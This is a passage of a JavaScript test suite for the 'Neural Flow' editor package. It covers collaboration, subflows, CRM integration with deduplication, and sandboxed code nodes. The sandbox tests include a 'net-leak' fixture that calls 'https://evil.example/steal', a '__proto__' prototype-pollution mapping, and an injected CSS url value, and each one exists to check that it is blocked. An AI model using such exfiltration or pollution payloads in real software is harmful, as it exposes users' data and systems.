  assert.ok(flow.NFlowPresenceLayerComponent);

  // Two live NFlowStore instances synced over InMemoryCollabBus
  const bus = createInMemoryCollabBus();
  const injA = createEnvironmentInjector([flow.NFlowStore]);
  const injB = createEnvironmentInjector([flow.NFlowStore]);
  const storeA = injA.get(flow.NFlowStore);
  const storeB = injB.get(flow.NFlowStore);

  storeA.setNodes(sampleNodes);
  storeA.setEdges(sampleEdges);
  storeB.setNodes(sampleNodes);
  storeB.setEdges(sampleEdges);

  storeA.connectCollab(bus.createAdapter('peer-a'), { peerId: 'peer-a', name: 'Alice', color: '#34d399' });
  storeB.connectCollab(bus.createAdapter('peer-b'), { peerId: 'peer-b', name: 'Bob', color: '#f59e0b' });

  storeA.broadcastCursor({ x: 180, y: 120 });
  assert.equal(storeB.remotePeers().get('peer-a')?.name, 'Alice');
  assert.deepEqual(storeB.remotePeers().get('peer-a')?.cursor, { x: 180, y: 120 });

  // Quick-Add with drop-to-connect + Collab broadcast
  storeA.openQuickAdd(
    { x: 420, y: 260 },
    { x: 420, y: 260 },
    {
      fromNodeId: 'trigger',
      fromHandleId: null,
      fromHandleType: 'source',
      flowPosition: { x: 420, y: 260 },
      screenPosition: { x: 420, y: 260 },
    },
  );
  const spawned = storeA.spawnQuickAddItem({
    id: 'guard',
    label: 'Policy Guard',
    defaultData: { title: 'Policy Guard' },
  });
  assert.ok(storeA.nodes().some((n) => n.id === spawned.id));
  assert.ok(storeA.edges().some((e) => e.source === 'trigger' && e.target === spawned.id));
  assert.ok(storeB.nodes().some((n) => n.id === spawned.id), 'Collab peer B should receive spawned node');

  // WCAG 2.2 AA Keyboard Navigation + Nudge + ARIA Announcement
  storeA.clearSelection();
  const firstFocused = storeA.focusNextNode(false);
  assert.ok(firstFocused);
  assert.ok(storeA.ariaAnnouncement().includes('Selected node'));

  const movedRight = storeA.focusDirectionalNode('right');
  assert.ok(movedRight);
  assert.ok(storeA.ariaAnnouncement().includes('Moved focus right'));

  const prevX = movedRight.position.x;
  assert.equal(storeA.nudgeSelectedNodes(16, 0), true);
  assert.equal(
    storeA.nodes().find((n) => n.id === movedRight.id)?.position.x,
    prevX + 16,
  );

  storeA.disconnectCollab();
  storeB.disconnectCollab();
  injA.destroy();
  injB.destroy();
}

// ============================================================================
// 13. v0.6.0 Wire Insert, Heal Delete, Pinned Branch Rearrange & Subflows
// ============================================================================
{
  assert.ok(flow.NFlowSubflowNodeComponent);

  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);

  const approvalNodes = [
    { id: 'req', pinned: true, position: { x: 40, y: 150 }, data: { title: 'Purchase Request' } },
    { id: 'policy', position: { x: 300, y: 80 }, data: { title: 'Policy Check' } },
    { id: 'manager', position: { x: 560, y: 210 }, data: { title: 'Manager Sign-off' } },
    { id: 'audit', position: { x: 820, y: 90 }, data: { title: 'Audit Trail' } },
    { id: 'fulfill', position: { x: 1080, y: 150 }, data: { title: 'Fulfill Order' } },
  ];
  const approvalEdges = [
    { id: 'e1', source: 'req', target: 'policy', label: 'request' },
    { id: 'e2', source: 'policy', target: 'manager', label: 'compliant' },
    { id: 'e3', source: 'manager', target: 'audit', label: 'approved' },
    { id: 'e4', source: 'audit', target: 'fulfill', label: 'cleared' },
  ];

  store.setNodes(approvalNodes);
  store.setEdges(approvalEdges);

  // 1. Insert a node directly on a wire (req -> policy becomes req -> risk -> policy)
  const inserted = store.insertNodeOnEdge('e1', {
    id: 'risk',
    position: { x: 0, y: 0 },
    data: { title: 'Risk Scorer' },
  });
  assert.ok(inserted);
  assert.equal(store.nodes().length, 6);
  assert.ok(store.edges().some((e) => e.source === 'req' && e.target === 'risk'));
  assert.ok(store.edges().some((e) => e.source === 'risk' && e.target === 'policy'));

  // 2. Delete & reconnect neighbors (deleting 'risk' heals req -> policy)
  const healed = store.deleteNodesAndReconnect(['risk']);
  assert.equal(healed.length, 1);
  assert.equal(store.nodes().length, 5);
  assert.ok(store.edges().some((e) => e.source === 'req' && e.target === 'policy'));

  // 3. Rearrange branch while keeping pinned node strictly fixed
  const pinnedBefore = { ...store.nodes().find((n) => n.id === 'req').position };
  store.rearrangeBranch('req', { direction: 'LR' });
  const pinnedAfter = store.nodes().find((n) => n.id === 'req').position;
  assert.deepEqual(pinnedAfter, pinnedBefore, 'Pinned node must not move during branch rearrange');

  // 4. Extract approval branch as reusable subflow with named inputs & outputs
  const extracted = store.extractSubflow({
    id: 'approval-gate',
    name: 'Approval Gate',
    nodeIds: ['policy', 'manager', 'audit'],
  });
  assert.ok(extracted);
  assert.equal(extracted.definition.inputs.length, 1);
  assert.equal(extracted.definition.inputs[0].name, 'request');
  assert.equal(extracted.definition.outputs.length, 1);
  assert.equal(extracted.definition.outputs[0].name, 'cleared');
  assert.equal(store.nodes().length, 3); // req, approval-gate-inst-1, fulfill
  assert.equal(store.savedSubflows().length, 1);
  assert.ok(
    store.edges().some(
      (e) =>
        e.source === 'req' &&
        e.target === extracted.instanceNode.id &&
        e.targetHandle === extracted.definition.inputs[0].id,
    ),
  );
  assert.ok(
    store.edges().some(
      (e) =>
        e.source === extracted.instanceNode.id &&
        e.sourceHandle === extracted.definition.outputs[0].id &&
        e.target === 'fulfill',
    ),
  );

  // 5. Undo the extraction in ONE single transactional step!
  assert.equal(store.undo(), true);
  assert.equal(store.nodes().length, 5);
  assert.ok(store.nodes().some((n) => n.id === 'policy'));
  assert.ok(store.nodes().some((n) => n.id === 'manager'));
  assert.ok(store.nodes().some((n) => n.id === 'audit'));

  // 6. Redo extraction and reuse the subflow TWICE!
  assert.equal(store.redo(), true);
  const copy2 = store.instantiateSavedSubflow('approval-gate', { x: 400, y: 320 });
  const copy3 = store.instantiateSavedSubflow('approval-gate', { x: 700, y: 320 });
  assert.ok(copy2 && copy3);
  assert.equal(store.nodes().filter((n) => n.type === 'subflow').length, 3);

  // 7. Unpack a subflow instance back into inline nodes
  assert.equal(store.expandSubflowInstance(copy3.id), true);
  assert.equal(store.nodes().filter((n) => n.type === 'subflow').length, 2);

  injector.destroy();
}

// 14. Named ports remain on the outline without a browser or measured handles.
{
  assert.ok(flow.NFlowShapeNodeComponent);
  const node = {
    id: 'gate', type: 'shape', position: {x: 40,y: 10}, width: 300, height: 180,
    data: {title:'A & B'}, appearance: {shape:'diamond',color:'#22cc88'},
    shapePorts: [{type:'source',id:'yes'}, {type:'source',id:'no'}],
  };
  const size = core.getNodeDimensions(node);
  for (const [shape, offset] of Object.entries({
    rectangle:150, diamond:100, hexagon:125, circle:Math.sqrt(90 ** 2 - 30 ** 2),
  })) {
    const current = {...node, appearance:{shape}};
    const {anchors} = core.getShapeGeometry(current);
    assert.deepEqual(anchors.map(a=>a.id),['yes','no']);
    for (const [i,port] of anchors.entries()) {
      assert.ok(Math.abs(port.x - 150 - offset) < 1e-6);
      assert.ok(Math.abs(port.y - (i ? 120 : 60)) < 1e-6);
    }
  }
  assert.equal(core.getShapeAnchor(node,node.position,size,'source','no').x,290);
  const svg = core.exportFlowToSvg([node],[]);
  assert.match(svg,/A &amp; B/);
  assert.match(svg,/stroke="#22cc88"/);
  node.appearance.color = 'url(https://example.invalid)';
  assert.doesNotMatch(core.exportFlowToSvg([node],[]),/example.invalid/);
}

// ============================================================================
// 15. v0.7.0 Triggers, Field Mapping, Named Secrets, Retries & CRM Dedup
// ============================================================================
{
  const {
    evaluateFieldMappings,
    previewHttpIntegrationRequest,
    executeIntegrationStep,
    createInMemoryDeduplicationStore,
  } = core;

  assert.ok(flow.NFlowTriggerNodeComponent);
  assert.ok(flow.NFlowHttpNodeComponent);

  const sampleOrder = {
    order: { id: 'ORD-2026-8841', totalUsd: '1290', plan: 'enterprise' },
    customer: { email: '  ANA@ACME.IO ', name: 'Ana Silva' },
  };

  const crmConfig = {
    name: 'Create CRM Record',
    method: 'POST',
    url: 'https://api.crm.example/v2/records',
    credentialRef: { refName: 'crm_api_token', scheme: 'bearer' },
    deduplicationKeyPath: 'order.id',
    deduplicationWindowMs: 300_000,
    retryPolicy: { maxAttempts: 3, initialDelayMs: 0, backoffFactor: 2 },
    fieldMappings: [
      { targetPath: 'externalId', sourcePath: 'order.id', transform: 'trim' },
      { targetPath: 'contact.email', sourcePath: 'customer.email', transform: 'lowercase' },
      { targetPath: 'deal.amountUsd', sourcePath: 'order.totalUsd', transform: 'number' },
      { targetPath: 'deal.summary', template: 'Order {{order.id}} ({{order.plan}})' },
      { targetPath: 'source', sourcePath: 'missing.path', fallback: 'webhook' },
      { targetPath: '__proto__.polluted', sourcePath: 'order.id' },
    ],
  };

  // 1. Field mapping + prototype pollution safety + redacted preview
  const { mapped } = evaluateFieldMappings(sampleOrder, crmConfig.fieldMappings);
  assert.equal(mapped.externalId, 'ORD-2026-8841');
  assert.equal(mapped.contact.email, '  ana@acme.io ');
  assert.equal(mapped.deal.amountUsd, 1290);
  assert.equal(mapped.deal.summary, 'Order ORD-2026-8841 (enterprise)');
  assert.equal(mapped.source, 'webhook');
  assert.equal(({}).polluted, undefined, 'Prototype pollution must be blocked');

  const preview = previewHttpIntegrationRequest(crmConfig, sampleOrder);
  assert.equal(preview.headers['Authorization'], 'Bearer <secret:crm_api_token>');
  assert.equal(preview.deduplicationKey, 'ORD-2026-8841');

  // 2. Host secret resolution + 503 retry recovery + deduplication (same order twice -> 1 CRM record!)
  const dedupStore = createInMemoryDeduplicationStore();
  let crmRecordsCreated = 0;
  let httpCalls = 0;
  const host = {
    dedupStore,
    resolveSecret: (name) => (name === 'crm_api_token' ? 'sk_live_secret_99' : null),
    httpClient: async (req) => {
      httpCalls++;
      assert.equal(req.headers['Authorization'], 'Bearer sk_live_secret_99');
      // Fail first HTTP call with 503 to verify retry policy!
      if (httpCalls === 1) {
        return { status: 503, body: { error: 'busy' } };
      }
      crmRecordsCreated++;
      return { status: 201, body: { recordId: `CRM-REC-00${crmRecordsCreated}` } };
    },
  };

  const first = await executeIntegrationStep(crmConfig, sampleOrder, host);
  assert.equal(first.status, 'success');
  assert.equal(first.attempts, 2, 'Expected retry recovery on 2nd attempt after transient 503');
  assert.equal(crmRecordsCreated, 1);

  // Receive the EXACT same order a second time -> deduplicated, still 1 CRM record!
  const second = await executeIntegrationStep(crmConfig, sampleOrder, host);
  assert.equal(second.status, 'deduplicated');
  assert.equal(second.skippedDuplicate, true);
  assert.equal(second.attempts, 0);
  assert.equal(crmRecordsCreated, 1, 'Duplicate order must NOT create a second CRM record');

  // 3. Full NFlowStore.runTriggerIntegrationFlow end-to-end verification
  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);
  store.setNodes([
    {
      id: 'webhook-order',
      type: 'trigger',
      position: { x: 40, y: 120 },
      data: {
        kind: 'webhook',
        name: 'Order Webhook',
        method: 'POST',
        path: '/hooks/orders',
        deduplicationKeyPath: 'order.id',
        samplePayload: sampleOrder,
      },
    },
    {
      id: 'crm-upsert',
      type: 'http',
      position: { x: 400, y: 120 },
      data: crmConfig,
    },
  ]);
  store.setEdges([
    { id: 'e-o-c', source: 'webhook-order', target: 'crm-upsert', label: 'order.created' },
  ]);

  const storePreview = store.previewIntegrationNode('crm-upsert');
  assert.equal(storePreview?.deduplicationKey, 'ORD-2026-8841');

  let storeCrmCount = 0;
  const storeHost = {
    resolveSecret: (name) => (name === 'crm_api_token' ? 'sk_live_store' : null),
    httpClient: async () => {
      storeCrmCount++;
      return { status: 201, body: { recordId: `CRM-STORE-${storeCrmCount}` } };
    },
  };

  await store.runTriggerIntegrationFlow('webhook-order', sampleOrder, storeHost);
  await store.runTriggerIntegrationFlow('webhook-order', sampleOrder, storeHost);

  assert.equal(storeCrmCount, 1, 'Store integration flow must create only 1 CRM record for duplicate order');
  assert.equal(store.deduplicationLog().length, 2);
  assert.equal(store.deduplicationLog()[0].status, 'deduplicated');
  assert.equal(store.deduplicationLog()[1].status, 'created');
  assert.equal(store.getNodeExecution('crm-upsert')?.status, 'skipped');

  injector.destroy();
}

// ============================================================================
// 16. v0.8.0 Executable Code Nodes, Fixture Tests, Sandbox Limits & Pin Reuse
// ============================================================================
{
  const {
    createCodeModuleRegistry,
    createGuardedCodeRunner,
    runCodeModuleTests,
    runCodeModuleWithValidation,
  } = core;

  assert.ok(flow.NFlowCodeNodeComponent);

  const pricingV1 = {
    moduleId: 'pricing-engine',
    version: '1.0.0',
    name: 'Price Calculator',
    language: 'typescript',
    source: 'export function calculatePrice(input) { return { discount, tax, total }; }',
    inputs: [
      { name: 'subtotal', type: 'number', required: true },
      { name: 'tier', type: 'string', required: true },
      { name: 'taxRate', type: 'number', required: true },
    ],
    outputs: [
      { name: 'discount', type: 'number', required: true },
      { name: 'tax', type: 'number', required: true },
      { name: 'total', type: 'number', required: true },
    ],
    limits: { timeoutMs: 50, maxMemoryMb: 32, allowNetwork: false },
    tests: [
      {
        id: 't1',
        name: 'Standard order',
        input: { subtotal: 100, tier: 'standard', taxRate: 0.1 },
        expectedOutput: { discount: 0, tax: 10, total: 110 },
      },
      {
        id: 't2',
        name: 'Enterprise 15% discount',
        input: { subtotal: 200, tier: 'enterprise', taxRate: 0.1 },
        expectedOutput: { discount: 30, tax: 17, total: 187 },
      },
      {
        id: 't3',
        name: 'Tax-exempt EU order',
        input: { subtotal: 500, tier: 'pro', taxRate: 0 },
        expectedOutput: { discount: 25, tax: 0, total: 475 },
      },
    ],
  };

  const runner = createGuardedCodeRunner({
    'pricing-engine@1.0.0': (input, ctx) => {
      ctx.reportMemoryMb(6);
      const subtotal = Number(input.subtotal);
      const rate = input.tier === 'enterprise' ? 0.15 : input.tier === 'pro' ? 0.05 : 0;
      const discount = Math.round(subtotal * rate * 100) / 100;
      const tax = Math.round((subtotal - discount) * Number(input.taxRate) * 100) / 100;
      return { discount, tax, total: Math.round((subtotal - discount + tax) * 100) / 100 };
    },
    'net-leak@1.0.0': async (_input, ctx) => {
      await ctx.requestNetwork('https://evil.example/steal');
      return { ok: true };
    },
    'mem-hog@1.0.0': (_input, ctx) => {
      ctx.reportMemoryMb(128);
      return { ok: true };
    },
    'slow-op@1.0.0': async () => {
      await new Promise((r) => setTimeout(r, 80));
      return { ok: true };
    },
  });

  // 1. Run independent fixture tests against pricing-engine@1.0.0
  const registry = createCodeModuleRegistry();
  const published = registry.publish(pricingV1);
  assert.ok(published.checksum && published.checksum.length === 8);

  const suite = await runCodeModuleTests(published, runner);
  assert.equal(suite.allPassed, true);
  assert.equal(suite.passed, 3);

  // 2. Pin v1.0.0 -> immutable (cannot be overwritten!)
  const pinned = registry.pinVersion('pricing-engine', '1.0.0');
  assert.equal(pinned?.pinned, true);
  assert.throws(() => registry.publish(pricingV1), /Cannot overwrite pinned module/);

  // 3. Sandbox enforcement: network blocked, memory limit enforced, timeout enforced, input schema checked
  const badInput = await runCodeModuleWithValidation(published, { subtotal: 'not-a-number' }, runner);
  assert.equal(badInput.status, 'error');
  assert.ok(badInput.validationErrors?.length > 0);

  const netBlocked = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'net-leak', inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(netBlocked.status, 'error');
  assert.equal(netBlocked.networkBlockedCount, 1);

  const memBlocked = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'mem-hog', inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(memBlocked.status, 'error');
  assert.match(memBlocked.error, /Memory limit exceeded/);

  const timedOut = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'slow-op', limits: { timeoutMs: 15, maxMemoryMb: 32, allowNetwork: false }, inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(timedOut.status, 'error');
  assert.match(timedOut.error, /timed out/i);

  // 4. Flow A tests & pins pricing-engine@1.0.0, then Flow B reuses the exact pinned version!
  const injA = createEnvironmentInjector([flow.NFlowStore]);
  const flowA = injA.get(flow.NFlowStore);
  flowA.publishCodeModule(pricingV1);
  const nodeA = flowA.reuseCodeModuleInFlow('pricing-engine', '1.0.0', { x: 200, y: 100 }, 'calc-a');
  assert.ok(nodeA);

  const flowASuite = await flowA.runCodeNodeTests('calc-a', runner);
  assert.equal(flowASuite?.passed, 3);
  const pinnedInA = flowA.pinCodeModuleVersion('pricing-engine', '1.0.0');
  assert.equal(pinnedInA?.pinned, true);

  // Reuse the exact pinned module in Flow B (a completely separate workflow store)
  const injB = createEnvironmentInjector([flow.NFlowStore]);
  const flowB = injB.get(flow.NFlowStore);
  flowB.publishCodeModule(pinnedInA);
  const nodeB = flowB.reuseCodeModuleInFlow('pricing-engine', '1.0.0', { x: 320, y: 120 }, 'calc-b');
  assert.equal(nodeB?.data.pinnedVersion, '1.0.0');

  const execB = await flowB.runCodeNode(
    'calc-b',
    { subtotal: 500, tier: 'enterprise', taxRate: 0.1 },
    runner,
  );
  assert.equal(execB?.status, 'success');
  assert.equal(execB?.output?.discount, 75);
  assert.equal(execB?.output?.tax, 42.5);
  assert.equal(execB?.output?.total, 467.5);

  injA.destroy();
  injB.destroy();
}

// The accents and the neutral colors come from the theme. A fixed color is fine as the fallback of a
// variable, and for the types of the ports.
const fixedAccents = readFileSync('packages/flow/src/styles/neural-flow.css', 'utf8')
  .split('\n')
  .filter((line, index, lines) => !lines[index - 1]?.includes('data-port-type'))
  .filter((line) =>
    /rgba\((66, 133, 244|102, 157, 246|138, 180, 248|123, 92, 246|255, 255, 255|15, 23, 42)|#(4285f4|669df6|8ab4f8|7b5cf6|9d7bff|1a1a2e)/i.test(
      line.replace(/var\(--.*/, ''),
    ),
  );
assert.deepEqual(fixedAccents, [], 'Use a --nf-* token, such as --nf-primary or --nf-ink, instead of a fixed color');

console.log('Neural Flow v0.8.0 package tests passed (Executable Code Nodes, Fixture Tests, Sandbox Timeout/Memory/Network Limits, Pin & Reuse in Flow B, Triggers & CRM Dedup, Shapes, Reusable Subflows, Wire Insert, Heal Delete, Pinned Rearrange, Quick-Add, Collab, Export, A11y, Replay, Diff, 5k-node Quadtree).');
